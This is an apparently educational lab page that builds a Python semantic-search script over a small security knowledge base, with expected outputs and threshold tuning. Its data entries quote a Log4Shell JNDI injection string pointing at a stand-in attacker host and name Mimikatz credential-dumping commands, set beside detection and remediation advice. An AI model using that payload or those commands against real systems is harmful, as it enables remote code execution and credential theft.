# Lab — Exercise 3: Semantic Search over a Security Knowledge Base

> **How to use this page:** Read the [lecture](lecture.md) first. Then follow each step in order and write the code into your script file as you go. By the final step you have a complete, runnable Python script.

---

## Step 1: Create your script file

Create a new file called `03_semantic_search.py` in this folder.

---

## Step 2: Add the imports and knowledge base

The knowledge base is a list of dicts. The `text` field is what gets encoded and matched against; `title` and `id` are returned as metadata with each result.

```python
import numpy as np
from sklearn.metrics.pairwise import cosine_similarity
from sentence_transformers import SentenceTransformer

KNOWLEDGE_BASE = [
    {
        "id": "log4shell",
        "title": "CVE-2021-44228 Log4Shell",
        "text": (
            "Critical RCE in Apache Log4j2. Attack vector: inject ${jndi:ldap://attacker/x} "
            "into any logged field. No authentication required. Remediation: upgrade to 2.17.1+. "
            "Detection: outbound LDAP from app servers, jndi patterns in HTTP headers and User-Agent."
        ),
    },
    {
        "id": "mimikatz",
        "title": "Mimikatz Credential Theft",
        "text": (
            "Extracts plaintext passwords and NTLM hashes from Windows LSASS memory. "
            "Techniques: sekurlsa::logonpasswords, lsadump::dcsync, Golden Ticket attacks. "
            "Detection: LSASS memory access by non-system processes (Sysmon Event 10). "
            "Mitigations: Credential Guard, disable WDigest, Protected Users group."
        ),
    },
    {
        "id": "ransomware_response",
        "title": "Ransomware Incident Response Playbook",
        "text": (
            "Phase 1 (0-30 min): Confirm indicators, identify Patient Zero, assess blast radius. "
            "Phase 2: Isolate via VLAN, do NOT shutdown. Disable accounts, block C2 at perimeter. "
            "Phase 3: Remove persistence, reset all credentials, patch initial access vector. "
            "Phase 4: Restore from clean backups, prioritise critical systems, monitor for re-infection."
        ),
    },
    {
        "id": "lateral_movement",
        "title": "Lateral Movement Detection",
        "text": (
            "Detect lateral movement with: SMB authentication anomalies (Event 4624 type 3), "
            "unusual RDP connections, PsExec or WMI remote execution, Pass-the-Hash indicators. "
            "Baseline normal admin behaviour first. Alert on admin tools appearing on non-admin hosts."
        ),
    },
    {
        "id": "phishing",
        "title": "Phishing Email Analysis",
        "text": (
            "Identify phishing by checking: SPF/DKIM/DMARC alignment, sender domain age, "
            "URL redirect chains, attachment hashes against VirusTotal. "
            "Spear-phishing uses OSINT from LinkedIn and social media to target specific individuals."
        ),
    },
    {
        "id": "network_segmentation",
        "title": "Network Segmentation for Defence",
        "text": (
            "Segment networks to limit blast radius: DMZ for internet-facing services, "
            "separate VLAN for OT/ICS systems, isolated network for domain controllers. "
            "Implement zero-trust: verify every request, assume breach mentality. "
            "Microsegmentation with host-based firewall rules prevents lateral movement."
        ),
    },
]

QUERIES = [
    "how do I detect mimikatz credential dumping?",
    "what should I do when ransomware hits?",
    "how to prevent attackers from moving between systems?",
]
```

---

## Step 3: Load the model and index the knowledge base

Encoding all documents once up front (Phase 1 — indexing) means queries can be answered quickly because only the query itself needs encoding at search time.

Add this to your file:

```python
model = SentenceTransformer("all-MiniLM-L6-v2")
kb_texts = [doc["text"] for doc in KNOWLEDGE_BASE]
kb_embeddings = model.encode(kb_texts)

print(f"Indexed {len(KNOWLEDGE_BASE)} documents.")
print(f"Embedding matrix shape: {kb_embeddings.shape}")
```

Run your file. You should see:

```text
Indexed 6 documents.
Embedding matrix shape: (6, 384)
```

---

## Step 4: Implement the search function

`search` encodes the query, computes cosine similarity against all indexed documents, sorts by score descending, and returns the top k `(score, doc)` pairs.

```python
def search(query, top_k=3, min_score=0.0):
    query_emb = model.encode([query])
    sims = cosine_similarity(query_emb, kb_embeddings)[0]
    top_indices = np.argsort(sims)[::-1][:top_k]
    results = [(float(sims[i]), KNOWLEDGE_BASE[i]) for i in top_indices]
    return [(score, doc) for score, doc in results if score >= min_score]
```

---

## Step 5: Run all 3 queries and print ranked results

The loop asks each query and prints the three best documents with their scores.

```python
print()
for query in QUERIES:
    results = search(query, top_k=3)
    print(f"Query: {query}")
    for score, doc in results:
        print(f"  {score:.4f} | {doc['title']}")
    print()
```

Run your file. You should see:

```text
Query: how do I detect mimikatz credential dumping?
  0.4056 | Mimikatz Credential Theft
  0.3625 | Lateral Movement Detection
  0.2496 | CVE-2021-44228 Log4Shell

Query: what should I do when ransomware hits?
  0.2254 | Ransomware Incident Response Playbook
  0.2215 | Phishing Email Analysis
  0.1662 | Mimikatz Credential Theft

Query: how to prevent attackers from moving between systems?
  0.3891 | Network Segmentation for Defence
  0.2431 | Lateral Movement Detection
  0.2054 | Mimikatz Credential Theft
```

The right document is first for all three queries. The last query has two good answers, network segmentation and lateral movement, and they take the first two places.

Now look at the ransomware query. The playbook wins with 0.2254 against 0.2215 for the phishing document, which is almost a tie. The reason is in the data: the text of the playbook never uses the word "ransomware". Only the title does, and the title is not encoded. If you encode `doc["title"] + ". " + doc["text"]` instead, the playbook scores 0.6208 for this query.

---

## Step 6: Threshold filtering (bonus)

A search without a threshold always returns k results, even for a question the knowledge base cannot answer. The `min_score` parameter already built into the `search` function from Step 4 drops results with a low score. The code tries three queries with two thresholds, 0.4 and 0.2. The last query has nothing to do with security.

```python
THRESHOLD_QUERIES = [
    "what is network segmentation?",
    "what should I do when ransomware hits?",
    "best pizza restaurants nearby",
]
for min_score in (0.4, 0.2):
    for threshold_query in THRESHOLD_QUERIES:
        filtered = search(threshold_query, top_k=6, min_score=min_score)
        print(f"Query: {threshold_query}")
        print(f"Documents above threshold {min_score}: {len(filtered)}")
        for score, doc in filtered:
            print(f"  {score:.4f} | {doc['title']}")
    print()

print("--- Exercise 3 complete. Open solution_semantic_search.py to compare. ---")
print("--- Next: stage4_genai/03_llm_api/ ---")
```

Run your file. You should see:

```text
Query: what is network segmentation?
Documents above threshold 0.4: 1
  0.4338 | Network Segmentation for Defence
Query: what should I do when ransomware hits?
Documents above threshold 0.4: 0
Query: best pizza restaurants nearby
Documents above threshold 0.4: 0

Query: what is network segmentation?
Documents above threshold 0.2: 1
  0.4338 | Network Segmentation for Defence
Query: what should I do when ransomware hits?
Documents above threshold 0.2: 2
  0.2254 | Ransomware Incident Response Playbook
  0.2215 | Phishing Email Analysis
Query: best pizza restaurants nearby
Documents above threshold 0.2: 0

--- Exercise 3 complete. Open solution_semantic_search.py to compare. ---
--- Next: stage4_genai/03_llm_api/ ---
```

At 0.4 the ransomware question gets no answer, exactly like the pizza question, although the right playbook is in the knowledge base. At 0.2 the playbook comes back, together with the phishing document, and the pizza question still returns nothing.

So 0.4 is too strict for this model and these documents. There is no threshold that fits every search. Write down some questions that your documents can answer and some that they cannot, look at the scores of both groups, and pick a number between them.

---

## Your completed script

At this point your file contains all the working code. If anything looks different, compare it with [solution_semantic_search.py](solution_semantic_search.py). The solution uses the same documents and queries and prints the same scores, with one extra test query and some lines of layout.

The sample outputs in this lab come from a real run of the lab code. On another computer the last digit of a score can differ.

Both points were also checked with more questions: 18 about topics in these documents and 8 about other things. The right document came first for 16 of the 18. "someone encrypted our file server, what now?" is one of the two that failed: it puts the ransomware playbook last. A threshold of 0.4 kept the right document for only 7 of the 18, and 0.2 kept it for 16. Neither threshold let any of the 8 off-topic questions through.

**Next step**

- Back to the [lesson index](../README.md)
